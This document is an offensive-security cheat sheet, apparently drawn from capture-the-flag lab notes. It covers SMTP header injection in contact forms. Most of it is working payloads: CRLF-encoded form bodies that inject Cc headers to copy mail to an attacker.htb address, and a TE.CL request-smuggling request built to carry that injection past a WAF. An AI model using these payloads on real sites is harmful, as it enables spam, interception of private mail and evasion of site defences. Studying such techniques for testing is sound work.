# SMTP Header Injection

A contact form that builds an email from input (reflecting e.g. the sender into `From:`) without stripping CRLF lets you inject SMTP headers - adding `Cc`/`Bcc`, spamming, or exfiltrating the mail to yourself.

Identify (`Testheader` shows up in the mail headers):

```
name=evilhacker&email=evil@attacker.htb%0d%0aTestheader:%20Testvalue&phone=123&message=Hello+Admin%21
```

Add yourself as a recipient (target `To`/`Cc`/`Bcc`):

```
name=evilhacker&email=evil@attacker.htb%0d%0aCc:%20evil@attacker.htb&phone=123&message=Hello+Admin%21
```

If the app appends text to your field (a `!`, a domain) it corrupts the injected address - end the injection with a throwaway header so the junk lands in it:

```
name=ryansam%40gmail.com%0d%0aCc:+evil@attacker.htb%0d%0aDoesNotExist:+True&phone=123&message=Hello+Admin
```

Check the inbox (e.g. `http://mail.smtpinjection.htb:<PORT>/`) for the copied mail.

## Via request smuggling (WAF bypass)

If a WAF blocks the `%0d%0a`, smuggle the injecting POST past it. This is a **TE.CL** smuggle whose chunk carries the contact-form request ([../Request Smuggling/te-cl.md](../Request%20Smuggling/te-cl.md)):

```http
GET /404 HTTP/1.1
Host: target.htb
Content-Length: 4
Transfer-Encoding: asdchunked

e0
POST /contact HTTP/1.1
Host: target.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 101

name=Test%0d%0aCc:+attacker@evil.htb%0d%0aDoesNotExist:+True&email=test@gmail.com&message=Hello+Admin
0

```

Two lengths must both be exact: the outer chunk size (`e0` = real byte length of the smuggled request, from the Inspector) and the smuggled `Content-Length` (101, the real body). Oversized chunk -> `Malformed chunked body`; wrong inner CL -> back-end hangs. Keep Update Content-Length off so the outer `Content-Length: 4` stays wrong.
